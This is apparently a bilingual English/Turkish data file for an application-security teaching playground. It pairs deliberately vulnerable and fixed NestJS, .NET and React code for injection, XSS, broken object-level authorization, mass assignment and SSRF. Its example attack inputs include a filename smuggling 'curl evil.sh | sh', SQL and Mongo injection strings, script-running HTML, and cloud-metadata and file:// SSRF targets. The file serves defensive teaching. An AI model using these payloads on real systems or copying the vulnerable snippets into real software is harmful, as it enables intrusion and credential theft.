/* Case 16: Application Security. Static results; texts { en, tr }; comments "EN ||| TR". */
(function () {
  'use strict';
  const T = (en, tr) => ({ en, tr });
  const good = (text, metric) => ({ tone: 'good', text, metric });
  const bad = (text, metric) => ({ tone: 'bad', text, metric });
  const crash = (text, metric) => ({ tone: 'crash', text, metric });

  (window.PLAYGROUND_CASES = window.PLAYGROUND_CASES || []).push({
    id: '16',
    title: T('Application Security', 'Uygulama Güvenliği (AppSec)'),
    summary: T(
      'Most security holes come from trusting outside input too much: text pasted into SQL or HTML becomes code, an id in the URL is assumed to belong to the caller, every field in the body is saved, and a URL from the user is fetched from inside your network.',
      'Güvenlik açıklarının çoğu dışarıdan gelen girdiye fazla güvenmekten doğar: SQL\'e ya da HTML\'e yapıştırılan metin koda dönüşür, URL\'deki id\'nin çağırana ait olduğu varsayılır, body\'deki her alan kaydedilir ve kullanıcının verdiği URL ağının içinden çağrılır.',
    ),
    rule: T(
      'Keep data apart from code (parameters, escaping, sanitizing). Check on the backend that the caller may touch this exact object. Accept only the fields you list. Never let the user choose where your server connects. Keep secrets and tokens out of code, logs and JavaScript.',
      'Veriyi koddan ayrı tut (parametre, escape, sanitize). Çağıranın tam olarak bu nesneye dokunabileceğini backend\'de kontrol et. Sadece listelediğin alanları kabul et. Sunucunun nereye bağlanacağını kullanıcıya asla bırakma. Secret\'ları ve token\'ları koddan, log\'lardan ve JavaScript\'ten uzak tut.',
    ),

    topics: [
      {
        id: 'injection',
        title: T('Injection: SQL, NoSQL & shell', 'Injection: SQL, NoSQL ve shell'),
        problem: T(
          'A search endpoint builds its SQL by pasting the user\'s text into the query string. Typing \' OR \'1\'=\'1 turns the WHERE clause into "always true" and returns every customer of every tenant.',
          'Bir arama endpoint\'i SQL\'ini kullanıcının metnini sorguya yapıştırarak oluşturuyor. \' OR \'1\'=\'1 yazmak WHERE koşulunu "her zaman doğru" yapıyor ve bütün tenant\'ların bütün müşterilerini döndürüyor.',
        ),
        stacks: {
          nest: {
            file: 'customers.service.ts',
            lang: 'typescript',
            broken: `
search(tenantId: string, q: string, sort: string) {
  // The user's text becomes part of the SQL itself. ||| Kullanıcının metni SQL'in kendisinin parçası oluyor.
  return this.prisma.$queryRawUnsafe(
    \`SELECT id, name, email FROM customers
     WHERE tenant_id = '\${tenantId}' AND name ILIKE '%\${q}%'
     ORDER BY \${sort}\`,
  );
}

// Thumbnail via the shell: the file name is interpreted by sh. ||| Shell ile thumbnail: dosya adı sh tarafından yorumlanıyor.
exec(\`convert uploads/\${file.originalname} -resize 256 out.png\`);`,
            fixed: `
const SORTABLE = { name: Prisma.sql\`name\`, created: Prisma.sql\`created_at\` } as const;

search(tenantId: string, q: string, sort: keyof typeof SORTABLE) {
  // Tagged template: values travel as parameters, never as SQL. ||| Tagged template: değerler SQL olarak değil parametre olarak gidiyor.
  return this.prisma.$queryRaw\`
    SELECT id, name, email FROM customers
    WHERE tenant_id = \${tenantId} AND name ILIKE \${'%' + q + '%'}
    ORDER BY \${SORTABLE[sort] ?? SORTABLE.name}\`;      // column from an allow-list ||| sütun izin listesinden
}

// No shell, arguments as an array, a file name we generated ourselves. ||| Shell yok, argümanlar dizi olarak, dosya adını kendimiz ürettik.
execFile('convert', [\`uploads/\${randomUUID()}.jpg\`, '-resize', '256', 'out.png']);`,
            derived: [
              { title: T('q = \' OR \'1\'=\'1 --', 'q = \' OR \'1\'=\'1 --'), broken: crash(T('Returns <strong>all 48,000 customers</strong> of every tenant', 'Bütün tenant\'ların <strong>48.000 müşterisinin tamamı</strong> dönüyor')), fixed: good(T('Searches for that literal text: 0 results', 'O metni aynen arıyor: 0 sonuç')) },
              { title: T('sort = (SELECT password_hash FROM users LIMIT 1)', 'sort = (SELECT password_hash FROM users LIMIT 1)'), broken: crash(T('Subquery runs; data leaks through error messages / ordering', 'Alt sorgu çalışıyor; veri hata mesajlarından / sıralamadan sızıyor')), fixed: good(T('Not in the allow-list → sorted by name', 'İzin listesinde yok → isme göre sıralanıyor')) },
              { title: T('Upload named "a.jpg; curl evil.sh | sh"', '"a.jpg; curl evil.sh | sh" adlı yükleme'), broken: crash(T('Attacker\'s script <strong>runs on the server</strong>', 'Saldırganın script\'i <strong>sunucuda çalışıyor</strong>')), fixed: good(T('Original name never reaches the command', 'Orijinal ad komuta hiç ulaşmıyor')) },
            ],
          },
          dotnet: {
            file: 'CustomerQueries.cs',
            lang: 'csharp',
            broken: `
public Task<List<Customer>> Search(Guid tenantId, string q) =>
    db.Customers
      // FromSqlRaw + interpolation = plain string formatting. ||| FromSqlRaw + interpolasyon = düz string birleştirme.
      .FromSqlRaw($"SELECT * FROM customers WHERE tenant_id = '{tenantId}' AND name LIKE '%{q}%'")
      .ToListAsync();`,
            fixed: `
public Task<List<Customer>> Search(Guid tenantId, string q) =>
    db.Customers
      // FromSql turns each {value} into a DbParameter. ||| FromSql her {değer}'i bir DbParameter'a çeviriyor.
      .FromSql($"SELECT * FROM customers WHERE tenant_id = {tenantId} AND name LIKE {"%" + q + "%"}")
      .ToListAsync();

// Even better: plain LINQ, which is always parameterized. ||| Daha da iyisi: her zaman parametreli olan düz LINQ.
// db.Customers.Where(c => c.TenantId == tenantId && EF.Functions.ILike(c.Name, $"%{q}%"))`,
            derived: [
              { title: T('q = \' OR 1=1 --', 'q = \' OR 1=1 --'), broken: crash(T('Every row of every tenant', 'Her tenant\'ın her satırı')), fixed: good(T('0 results, sent as @p1', '0 sonuç, @p1 olarak gönderildi')) },
            ],
          },
          react: {
            file: 'app/api/login/route.ts',
            lang: 'typescript',
            broken: `
// The body is passed straight into the Mongo filter. ||| Body doğrudan Mongo filtresine veriliyor.
export async function POST(req: Request) {
  const body = await req.json();
  const user = await db.collection('users').findOne({ email: body.email, apiKey: body.apiKey });
  if (!user) return Response.json({ error: 'Invalid' }, { status: 401 });
  return Response.json(await issueToken(user));
}`,
            fixed: `
const Login = z.object({
  email: z.string().email().max(254),
  apiKey: z.string().min(32).max(64),     // must be a STRING, an object is rejected ||| STRING olmalı, nesne reddediliyor
});

export async function POST(req: Request) {
  const parsed = Login.safeParse(await req.json());
  if (!parsed.success) return Response.json({ error: 'Invalid' }, { status: 400 });
  const user = await db.collection('users').findOne(parsed.data);
  if (!user) return Response.json({ error: 'Invalid' }, { status: 401 });
  return Response.json(await issueToken(user));
}`,
            derived: [
              { title: T('apiKey = { "$ne": null }', 'apiKey = { "$ne": null }'), broken: crash(T('Logged in as that user <strong>without the key</strong>', 'O kullanıcı olarak <strong>anahtar olmadan</strong> giriş yapıldı')), fixed: good(T('400: apiKey must be a string', '400: apiKey string olmalı')) },
            ],
          },
        },
        takeaways: [
          { title: T('Values travel separately', 'Değerler ayrı gider'), text: T('Parameterized queries, argument arrays and typed filters keep user data from ever being read as code.', 'Parametreli sorgular, argüman dizileri ve tipi belli filtreler, kullanıcı verisinin asla kod olarak okunmamasını sağlar.') },
          { title: T('Watch the "Raw" and "Unsafe" names', '"Raw" ve "Unsafe" isimlerine dikkat'), text: T('ORMs are safe by default. The holes are in $queryRawUnsafe, FromSqlRaw and exec, so review those lines first.', 'ORM\'ler varsayılan olarak güvenlidir. Açıklar $queryRawUnsafe, FromSqlRaw ve exec\'tedir; önce o satırları incele.') },
          { title: T('Names can\'t be parameters', 'İsimler parametre olamaz'), text: T('Column names and sort directions go through an allow-list. NoSQL fields go through a schema that only accepts strings.', 'Sütun adları ve sıralama yönleri izin listesinden geçer. NoSQL alanları sadece string kabul eden bir şemadan geçer.') },
        ],
      },

      {
        id: 'xss',
        title: T('XSS in rich text', 'Rich text\'te XSS'),
        problem: T(
          'A CMS lets editors format product descriptions with a rich-text editor, and the storefront renders the saved HTML with dangerouslySetInnerHTML. One description contains an &lt;img onerror> that sends every visitor\'s data to another site.',
          'Bir CMS, editörlerin ürün açıklamalarını bir rich text editörüyle biçimlendirmesine izin veriyor ve mağaza kaydedilen HTML\'i dangerouslySetInnerHTML ile gösteriyor. Bir açıklamada her ziyaretçinin verisini başka bir siteye gönderen bir &lt;img onerror> var.',
        ),
        stacks: {
          nest: {
            file: 'products.service.ts',
            lang: 'typescript',
            broken: `
async updateDescription(id: string, html: string) {
  // Saved exactly as received. ||| Geldiği gibi kaydediliyor.
  return this.db.product.update({ where: { id }, data: { descriptionHtml: html } });
}

// main.ts: no security headers, no CSP. ||| main.ts: güvenlik header'ı yok, CSP yok.`,
            fixed: `
import DOMPurify from 'isomorphic-dompurify';

async updateDescription(id: string, html: string) {
  const clean = DOMPurify.sanitize(html, {
    ALLOWED_TAGS: ['p', 'b', 'i', 'ul', 'ol', 'li', 'a', 'h2', 'h3', 'img'],
    ALLOWED_ATTR: ['href', 'src', 'alt'],               // no on* handlers, no style ||| on* yok, style yok
  });
  return this.db.product.update({ where: { id }, data: { descriptionHtml: clean } });
}

// main.ts: second line of defence. ||| main.ts: ikinci savunma hattı.
app.use(helmet({
  contentSecurityPolicy: { directives: { scriptSrc: ["'self'"], objectSrc: ["'none'"], frameAncestors: ["'none'"] } },
}));`,
            derived: [
              { title: T('Description contains &lt;img src=x onerror="fetch(…)">', 'Açıklamada &lt;img src=x onerror="fetch(…)"> var'), broken: crash(T('Stored as-is; runs for <strong>every visitor</strong>', 'Olduğu gibi kaydedildi; <strong>her ziyaretçi</strong> için çalışıyor')), fixed: good(T('Saved as &lt;img src="x"> (onerror removed)', '&lt;img src="x"> olarak kaydedildi (onerror silindi)')) },
              { title: T('&lt;a href="javascript:…">Click&lt;/a>', '&lt;a href="javascript:…">Tıkla&lt;/a>'), broken: bad(T('Runs on click', 'Tıklayınca çalışıyor')), fixed: good(T('href removed by DOMPurify', 'href DOMPurify tarafından silindi')) },
              { title: T('An inline &lt;script> slips in some other way', 'Satır içi bir &lt;script> başka bir yoldan giriyor'), broken: crash(T('Runs', 'Çalışıyor')), fixed: good(T('Blocked by CSP (script-src \'self\')', 'CSP tarafından engellendi (script-src \'self\')')) },
            ],
          },
          dotnet: {
            file: 'Product.cshtml',
            lang: 'csharp',
            broken: `
@* Razor escapes by default, Html.Raw turns that off. ||| Razor varsayılan olarak escape eder, Html.Raw bunu kapatır. *@
<section class="description">
    @Html.Raw(Model.DescriptionHtml)
</section>`,
            fixed: `
// Program.cs ||| Program.cs
builder.Services.AddSingleton<IHtmlSanitizer>(_ => new HtmlSanitizer());   // Ganss.Xss

// ProductService.cs: sanitize once, when saving. ||| ProductService.cs: bir kez, kaydederken sanitize et.
product.DescriptionHtml = sanitizer.Sanitize(request.DescriptionHtml);

@* Product.cshtml: raw output only for content that was sanitized on save. ||| Product.cshtml: ham çıktı sadece kaydederken sanitize edilmiş içerik için. *@
<section class="description">@Html.Raw(Model.DescriptionHtml)</section>`,
            derived: [
              { title: T('&lt;svg onload=…> in the description', 'Açıklamada &lt;svg onload=…>'), broken: crash(T('Runs for every visitor', 'Her ziyaretçi için çalışıyor')), fixed: good(T('Stripped on save', 'Kaydederken temizlendi')) },
            ],
          },
          react: {
            file: 'components/ProductDescription.tsx',
            lang: 'tsx',
            broken: `
export function ProductDescription({ product }: { product: Product }) {
  return (
    <>
      <div dangerouslySetInnerHTML={{ __html: product.descriptionHtml }} />
      {/* Seller website straight from the database. ||| Satıcı web sitesi doğrudan veritabanından. */}
      <a href={product.sellerUrl}>Visit seller</a>
    </>
  );
}`,
            fixed: `
import DOMPurify from 'dompurify';

const safeUrl = (u: string) => (/^https?:\\/\\//i.test(u) ? u : undefined);

export function ProductDescription({ product }: { product: Product }) {
  return (
    <>
      {/* Sanitized again on display, in case dirty HTML got in another way. ||| Kirli HTML başka yoldan girdiyse diye gösterirken tekrar sanitize ediliyor. */}
      <div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(product.descriptionHtml) }} />
      <a href={safeUrl(product.sellerUrl)} rel="noopener noreferrer">Visit seller</a>
    </>
  );
}`,
            derived: [
              { title: T('sellerUrl = "javascript:fetch(…)"', 'sellerUrl = "javascript:fetch(…)"'), broken: bad(T('Runs on click (React only warns)', 'Tıklayınca çalışıyor (React sadece uyarıyor)')), fixed: good(T('href dropped, link does nothing', 'href kaldırıldı, link hiçbir şey yapmıyor')) },
              { title: T('Product title with &lt;b>', 'Başlıkta &lt;b>'), broken: good(T('{title} is escaped by React', '{title} React tarafından escape ediliyor')), fixed: good(T('Same: plain {…} is always safe', 'Aynı: düz {…} her zaman güvenli')) },
            ],
          },
        },
        takeaways: [
          { title: T('React escapes, until you opt out', 'React escape eder, sen kapatana kadar'), text: T('dangerouslySetInnerHTML, javascript: URLs and innerHTML are the three doors. Review every one of them.', 'dangerouslySetInnerHTML, javascript: URL\'leri ve innerHTML üç kapıdır. Her birini incele.') },
          { title: T('Sanitize with a library, twice', 'Bir kütüphaneyle, iki kez sanitize et'), text: T('DOMPurify / HtmlSanitizer on save and on display. Never strip tags with your own regex.', 'Kaydederken ve gösterirken DOMPurify / HtmlSanitizer. Etiketleri asla kendi regex\'inle silme.') },
          { title: T('CSP as a safety net', 'Güvenlik ağı olarak CSP'), text: T('A Content Security Policy stops injected scripts from running even when a hole slips through. Start in report-only mode.', 'Content Security Policy, bir açık gözden kaçsa bile enjekte edilen script\'lerin çalışmasını durdurur. Report-only modunda başla.') },
        ],
      },

      {
        id: 'bola',
        title: T('BOLA: another tenant\'s invoice', 'BOLA: başka bir tenant\'ın faturası'),
        problem: T(
          'The invoice endpoint requires a login, so it looks protected. But it takes the tenant id from the URL and never checks that it is the caller\'s tenant. Changing 42 to 43 in the URL shows another company\'s invoices.',
          'Fatura endpoint\'i giriş istiyor, bu yüzden korumalı görünüyor. Ama tenant id\'yi URL\'den alıyor ve çağıranın tenant\'ı olup olmadığını hiç kontrol etmiyor. URL\'de 42\'yi 43 yapmak başka bir şirketin faturalarını gösteriyor.',
        ),
        stacks: {
          nest: {
            file: 'invoices.controller.ts',
            lang: 'typescript',
            broken: `
@UseGuards(JwtAuthGuard)                                   // "is logged in" only ||| sadece "giriş yapmış mı"
@Get('tenants/:tenantId/invoices/:id')
get(@Param('tenantId') tenantId: string, @Param('id') id: string) {
  // tenantId comes from the URL, which the caller controls. ||| tenantId, çağıranın kontrol ettiği URL'den geliyor.
  return this.db.invoice.findFirst({ where: { id, tenantId } });
}`,
            fixed: `
@UseGuards(JwtAuthGuard)
@Get('invoices/:id')
async get(@CurrentUser() user: AuthUser, @Param('id', ParseUUIDPipe) id: string) {
  // The tenant comes from the verified token, never from the request. ||| Tenant doğrulanmış token'dan geliyor, asla istekten değil.
  const invoice = await this.db.invoice.findFirst({ where: { id, tenantId: user.tenantId } });
  if (!invoice) throw new NotFoundException();             // 404, not 403: don't confirm it exists ||| 403 değil 404: var olduğunu doğrulama
  return toInvoiceDto(invoice);
}
// Better still: a Prisma client extension that adds tenantId to EVERY query automatically. ||| Daha da iyisi: HER sorguya tenantId'yi otomatik ekleyen bir Prisma client extension.`,
            derived: [
              { title: T('User of tenant 42 requests tenant 43\'s invoice', '42 numaralı tenant\'ın kullanıcısı 43\'ün faturasını istiyor'), broken: crash(T('<strong>200</strong> with the other company\'s invoice', 'Diğer şirketin faturasıyla <strong>200</strong>')), fixed: good(T('<strong>404</strong>, nothing revealed', '<strong>404</strong>, hiçbir şey açığa çıkmadı')) },
              { title: T('Script loops over ids 1…50,000', 'Script 1…50.000 id\'lerini geziyor'), broken: crash(T('Downloads every tenant\'s invoices', 'Her tenant\'ın faturalarını indiriyor')), fixed: good(T('Only its own invoices ever match', 'Sadece kendi faturaları eşleşiyor')) },
            ],
          },
          dotnet: {
            file: 'AppDb.cs',
            lang: 'csharp',
            broken: `
app.MapGet("/invoices/{id:guid}", async (Guid id, AppDb db) =>
    await db.Invoices.FindAsync(id) is { } inv ? Results.Ok(inv) : Results.NotFound())
   .RequireAuthorization();          // authenticated, but no ownership check ||| kimlik doğrulandı ama sahiplik kontrolü yok`,
            fixed: `
public class AppDb(DbContextOptions<AppDb> o, ICurrentTenant tenant) : DbContext(o)
{
    protected override void OnModelCreating(ModelBuilder b)
    {
        // Every query on Invoices gets "AND TenantId = @current" automatically. ||| Invoices üzerindeki her sorguya otomatik "AND TenantId = @current" ekleniyor.
        b.Entity<Invoice>().HasQueryFilter(i => i.TenantId == tenant.Id);
    }
}

app.MapGet("/invoices/{id:guid}", async (Guid id, AppDb db) =>
    await db.Invoices.FirstOrDefaultAsync(i => i.Id == id) is { } inv
        ? Results.Ok(InvoiceDto.From(inv)) : Results.NotFound())
   .RequireAuthorization();
// ICurrentTenant reads the tenant claim from the validated JWT. ||| ICurrentTenant tenant claim'ini doğrulanmış JWT'den okuyor.`,
            derived: [
              { title: T('Another tenant\'s invoice id', 'Başka bir tenant\'ın fatura id\'si'), broken: crash(T('200 with their invoice', 'Onların faturasıyla 200')), fixed: good(T('404 (filtered out by the global filter)', '404 (global filtre tarafından elendi)')) },
            ],
          },
          react: {
            file: 'pages/admin/Users.tsx',
            lang: 'tsx',
            broken: `
export function UsersPage() {
  const { user } = useAuth();
  // The only "protection" is hiding the button. ||| Tek "koruma" butonu gizlemek.
  return (
    <UserTable
      onDelete={user.role === 'admin' ? (id) => api.delete(\`/api/users/\${id}\`) : undefined}
    />
  );
}
// Backend: DELETE /api/users/:id has only JwtAuthGuard. ||| Backend: DELETE /api/users/:id sadece JwtAuthGuard'a sahip.`,
            fixed: `
export function UsersPage() {
  const { user } = useAuth();
  // Hiding the button is still nice UX… ||| Butonu gizlemek hâlâ iyi bir UX…
  return (
    <UserTable
      onDelete={user.role === 'admin' ? (id) => api.delete(\`/api/users/\${id}\`) : undefined}
    />
  );
}
// …but the backend decides: ||| …ama kararı backend veriyor:
// @Roles('admin') @UseGuards(JwtAuthGuard, RolesGuard)
// @Delete('users/:id') remove(@CurrentUser() u, @Param('id') id) { /* also scoped to u.tenantId */ }`,
            derived: [
              { title: T('Normal user sends DELETE /api/users/7 with curl', 'Normal kullanıcı curl ile DELETE /api/users/7 gönderiyor'), broken: crash(T('User 7 deleted', '7 numaralı kullanıcı silindi')), fixed: good(T('403 from RolesGuard', 'RolesGuard\'dan 403')) },
            ],
          },
        },
        takeaways: [
          { title: T('Logged in ≠ allowed', 'Giriş yapmış ≠ yetkili'), text: T('Authentication says who the caller is. Every endpoint still has to ask whether that caller may touch this specific object.', 'Authentication çağıranın kim olduğunu söyler. Her endpoint yine de bu çağıranın bu belirli nesneye dokunup dokunamayacağını sormalı.') },
          { title: T('Identity from the token', 'Kimlik token\'dan'), text: T('Tenant and user ids come from the verified token, not from the URL or body, and every query is filtered by them, ideally in one central place.', 'Tenant ve kullanıcı id\'leri URL\'den ya da body\'den değil doğrulanmış token\'dan gelir ve her sorgu bunlarla filtrelenir; ideali tek merkezi bir yerde.') },
          { title: T('The frontend only hides', 'Frontend sadece gizler'), text: T('Hidden buttons and routes are UX. An attacker calls the API directly, so role checks live on the backend.', 'Gizli butonlar ve sayfalar UX\'tir. Saldırgan API\'yi doğrudan çağırır; bu yüzden rol kontrolleri backend\'de yaşar.') },
        ],
      },

      {
        id: 'massassign',
        title: T('Mass assignment: "role": "admin"', 'Mass assignment: "role": "admin"'),
        problem: T(
          'The profile update endpoint saves the request body as it is. The form only sends name and bio, but anyone can add "role": "admin" or "tenantId" to the request, and the backend writes those too.',
          'Profil güncelleme endpoint\'i istek body\'sini olduğu gibi kaydediyor. Form sadece name ve bio gönderiyor, ama herkes isteğe "role": "admin" ya da "tenantId" ekleyebilir ve backend onları da yazıyor.',
        ),
        stacks: {
          nest: {
            file: 'profile.controller.ts',
            lang: 'typescript',
            broken: `
@Patch('me')
update(@CurrentUser() user: AuthUser, @Body() body: any) {
  // Every field in the body goes into the UPDATE. ||| Body'deki her alan UPDATE'e giriyor.
  return this.db.user.update({ where: { id: user.id }, data: body });
}
// …and returns the whole row, passwordHash included. ||| …ve satırın tamamını, passwordHash dahil, dönüyor.`,
            fixed: `
const UpdateProfile = z
  .object({
    name: z.string().min(1).max(100),
    bio: z.string().max(500).optional(),
  })
  .strict();                                   // unknown field → 400 ||| bilinmeyen alan → 400

@Patch('me')
async update(@CurrentUser() user: AuthUser, @Body(new ZodPipe(UpdateProfile)) dto: z.infer<typeof UpdateProfile>) {
  const updated = await this.db.user.update({ where: { id: user.id }, data: dto });
  return { id: updated.id, name: updated.name, bio: updated.bio };   // response DTO ||| cevap DTO'su
}
// With class-validator: new ValidationPipe({ whitelist: true, forbidNonWhitelisted: true }) globally. ||| class-validator ile: global new ValidationPipe({ whitelist: true, forbidNonWhitelisted: true }).`,
            derived: [
              { title: T('Body: { "name": "Ali", "role": "admin" }', 'Body: { "name": "Ali", "role": "admin" }'), broken: crash(T('User is now <strong>admin</strong>', 'Kullanıcı artık <strong>admin</strong>')), fixed: good(T('<strong>400</strong>: Unrecognized key "role"', '<strong>400</strong>: Tanınmayan alan "role"')) },
              { title: T('Body: { "tenantId": "rival" }', 'Body: { "tenantId": "rakip" }'), broken: crash(T('User moved into another company', 'Kullanıcı başka bir şirkete taşındı')), fixed: good(T('400', '400')) },
              { title: T('Look at the response', 'Cevaba bak'), broken: bad(T('Contains passwordHash, resetToken', 'passwordHash, resetToken içeriyor')), fixed: good(T('Only id, name, bio', 'Sadece id, name, bio')) },
            ],
          },
          dotnet: {
            file: 'ProfileEndpoints.cs',
            lang: 'csharp',
            broken: `
// The entity itself is bound from JSON: every property can be set. ||| Entity'nin kendisi JSON'dan bağlanıyor: her özellik ayarlanabilir.
app.MapPut("/me", async (User input, ClaimsPrincipal p, AppDb db) =>
{
    input.Id = p.GetUserId();
    db.Users.Update(input);                    // Role, IsEmailVerified, TenantId… all saved ||| Role, IsEmailVerified, TenantId… hepsi kaydediliyor
    await db.SaveChangesAsync();
    return Results.Ok(input);
});`,
            fixed: `
public record UpdateProfileRequest([MaxLength(100)] string Name, [MaxLength(500)] string? Bio);
public record ProfileResponse(Guid Id, string Name, string? Bio);

app.MapPut("/me", async (UpdateProfileRequest req, ClaimsPrincipal p, AppDb db) =>
{
    var user = await db.Users.SingleAsync(u => u.Id == p.GetUserId());
    user.Name = req.Name;                      // assigned one by one ||| tek tek atanıyor
    user.Bio = req.Bio;
    await db.SaveChangesAsync();
    return Results.Ok(new ProfileResponse(user.Id, user.Name, user.Bio));
});`,
            derived: [
              { title: T('{ "name": "Ali", "role": "Admin" }', '{ "name": "Ali", "role": "Admin" }'), broken: crash(T('Role saved as Admin', 'Rol Admin olarak kaydedildi')), fixed: good(T('"role" isn\'t on the DTO, so it\'s ignored', '"role" DTO\'da yok, yok sayılıyor')) },
            ],
          },
          react: {
            file: 'components/ProfileForm.tsx',
            lang: 'tsx',
            broken: `
// Sends the whole user object it got from GET /me back to PATCH /me. ||| GET /me'den aldığı bütün kullanıcı nesnesini PATCH /me'ye geri gönderiyor.
function onSave(values: Partial<User>) {
  return api.patch('/me', { ...currentUser, ...values });
}`,
            fixed: `
// Sends only the fields this form edits. ||| Sadece bu formun düzenlediği alanları gönderiyor.
function onSave(values: { name: string; bio?: string }) {
  return api.patch('/me', { name: values.name, bio: values.bio });
}
// The backend still rejects extra fields; this just avoids accidents. ||| Backend fazla alanları yine reddediyor; bu sadece kazaları önlüyor.`,
            derived: [
              { title: T('Stale currentUser has old email/role', 'Eski currentUser\'da eski e-posta/rol var'), broken: bad(T('Overwrites newer values on the server', 'Sunucudaki daha yeni değerlerin üstüne yazıyor')), fixed: good(T('Only name and bio change', 'Sadece name ve bio değişiyor')) },
            ],
          },
        },
        takeaways: [
          { title: T('List what you accept', 'Neyi kabul ettiğini listele'), text: T('A strict schema or a whitelisting ValidationPipe makes unknown fields an error instead of a database write.', 'Strict bir şema ya da whitelist yapan bir ValidationPipe, bilinmeyen alanları veritabanı yazması yerine hataya çevirir.') },
          { title: T('DTOs, both ways', 'İki yönde de DTO'), text: T('Never bind or return entities. A request DTO limits what can be written; a response DTO limits what can leak.', 'Entity\'leri asla bağlama ya da dönme. İstek DTO\'su neyin yazılabileceğini, cevap DTO\'su neyin sızabileceğini sınırlar.') },
          { title: T('Sensitive fields have their own endpoints', 'Hassas alanların kendi endpoint\'i olur'), text: T('Role, tenant and verification status change through separate admin flows with their own authorization, never through "update profile".', 'Rol, tenant ve doğrulama durumu, "profili güncelle" üzerinden değil, kendi yetki kontrolü olan ayrı admin akışlarıyla değişir.') },
        ],
      },

      {
        id: 'ssrf',
        title: T('SSRF: a link preview that reads AWS keys', 'SSRF: AWS anahtarlarını okuyan bir link önizleme'),
        problem: T(
          'The chat shows a preview for every link: the server fetches the URL and returns its title. An attacker posts http://169.254.169.254/… and the server, which runs on EC2, fetches its own AWS credentials and shows them in the preview.',
          'Sohbet her link için bir önizleme gösteriyor: sunucu URL\'yi çekip başlığını dönüyor. Saldırgan http://169.254.169.254/… paylaşıyor ve EC2\'de çalışan sunucu kendi AWS kimlik bilgilerini çekip önizlemede gösteriyor.',
        ),
        stacks: {
          nest: {
            file: 'link-preview.service.ts',
            lang: 'typescript',
            broken: `
async preview(url: string) {
  // Any scheme, any host, follows redirects, no timeout, no size limit. ||| Her şema, her host, yönlendirmeleri takip ediyor, zaman aşımı yok, boyut sınırı yok.
  const res = await fetch(url);
  const html = await res.text();
  return { title: extractTitle(html), snippet: html.slice(0, 300) };
}`,
            fixed: `
import { isPrivateIp } from './net';          // 10/8, 172.16/12, 192.168/16, 127/8, 169.254/16, ::1, fc00::/7

// The IP is checked at CONNECT time, so DNS rebinding can't swap it afterwards. ||| IP BAĞLANTI anında kontrol ediliyor; DNS rebinding sonradan değiştiremiyor.
const agent = new Agent({
  connect: {
    lookup: (host, opts, cb) => dns.lookup(host, opts, (err, addr, fam) =>
      err ? cb(err, addr, fam)
          : isPrivateIp(addr) ? cb(new Error('blocked address'), addr, fam) : cb(null, addr, fam)),
  },
});

async preview(raw: string) {
  const url = new URL(raw);
  if (!['http:', 'https:'].includes(url.protocol)) throw new BadRequestException('Unsupported URL');
  const res = await fetch(url, {
    dispatcher: agent, redirect: 'manual',      // a 302 to 169.254… is not followed ||| 169.254…'e 302 takip edilmiyor
    signal: AbortSignal.timeout(3000),
  });
  const html = await readUpTo(res, 512 * 1024); // at most 512 KB ||| en fazla 512 KB
  return { title: extractTitle(html) };
}`,
            derived: [
              { title: T('http://169.254.169.254/latest/meta-data/iam/…', 'http://169.254.169.254/latest/meta-data/iam/…'), broken: crash(T('Preview shows <strong>AWS access keys</strong>', 'Önizleme <strong>AWS erişim anahtarlarını</strong> gösteriyor')), fixed: good(T('Blocked: link-local address', 'Engellendi: link-local adres')) },
              { title: T('https://evil.com → 302 → http://localhost:6379', 'https://evil.com → 302 → http://localhost:6379'), broken: crash(T('Redirect followed into internal Redis', 'Yönlendirme takip edilip iç Redis\'e gidildi')), fixed: good(T('Redirect not followed; preview empty', 'Yönlendirme takip edilmedi; önizleme boş')) },
              { title: T('rebind.evil.com (public IP, then 127.0.0.1)', 'rebind.evil.com (önce genel IP, sonra 127.0.0.1)'), broken: crash(T('Connects to localhost', 'localhost\'a bağlanıyor')), fixed: good(T('Checked at connect time → blocked', 'Bağlantı anında kontrol → engellendi')) },
              { title: T('file:///etc/passwd', 'file:///etc/passwd'), broken: bad(T('Error message leaks details', 'Hata mesajı ayrıntı sızdırıyor')), fixed: good(T('400 unsupported URL', '400 desteklenmeyen URL')) },
            ],
          },
          dotnet: {
            file: 'Program.cs',
            lang: 'csharp',
            broken: `
builder.Services.AddHttpClient("preview");      // defaults: follows redirects, any address ||| varsayılan: yönlendirmeleri takip eder, her adres

app.MapGet("/preview", async (string url, IHttpClientFactory f) =>
    await f.CreateClient("preview").GetStringAsync(url));`,
            fixed: `
builder.Services.AddHttpClient("preview", c => c.Timeout = TimeSpan.FromSeconds(3))
    .ConfigurePrimaryHttpMessageHandler(() => new SocketsHttpHandler
    {
        AllowAutoRedirect = false,
        // Runs for every connection, with the IP that will really be used. ||| Her bağlantıda, gerçekten kullanılacak IP ile çalışıyor.
        ConnectCallback = async (ctx, ct) =>
        {
            var addrs = await Dns.GetHostAddressesAsync(ctx.DnsEndPoint.Host, ct);
            var ip = addrs.FirstOrDefault(a => !IpRules.IsPrivate(a))
                     ?? throw new HttpRequestException("Blocked address");
            var socket = new Socket(SocketType.Stream, ProtocolType.Tcp);
            await socket.ConnectAsync(ip, ctx.DnsEndPoint.Port, ct);
            return new NetworkStream(socket, ownsSocket: true);
        },
    });
// On AWS: require IMDSv2 (HttpTokens=required) so a plain GET can't read credentials. ||| AWS'de: IMDSv2'yi zorunlu kıl (HttpTokens=required); düz bir GET kimlik bilgilerini okuyamasın.`,
            derived: [
              { title: T('url = http://169.254.169.254/…', 'url = http://169.254.169.254/…'), broken: crash(T('Returns instance credentials', 'Sunucunun kimlik bilgilerini dönüyor')), fixed: good(T('HttpRequestException: Blocked address', 'HttpRequestException: Blocked address')) },
            ],
          },
          react: {
            file: 'components/AvatarFromUrl.tsx',
            lang: 'tsx',
            broken: `
// "Import avatar from URL": the server downloads whatever URL is typed. ||| "Avatarı URL'den al": sunucu yazılan URL ne olursa indiriyor.
async function onImport(url: string) {
  await api.post('/me/avatar/from-url', { url });
}`,
            fixed: `
// The browser downloads the image and uploads the FILE; the server never fetches a user URL. ||| Görseli tarayıcı indirip DOSYAYI yüklüyor; sunucu kullanıcı URL'sini hiç çekmiyor.
async function onImport(url: string) {
  const res = await fetch(url);                             // runs in the user's browser, outside your network ||| kullanıcının tarayıcısında, ağının dışında çalışıyor
  const blob = await res.blob();
  if (!blob.type.startsWith('image/')) return setError('Not an image');
  await uploadAvatar(new File([blob], 'avatar', { type: blob.type }));   // normal upload path (Case 15 checks) ||| normal yükleme yolu (Case 15 kontrolleri)
}`,
            derived: [
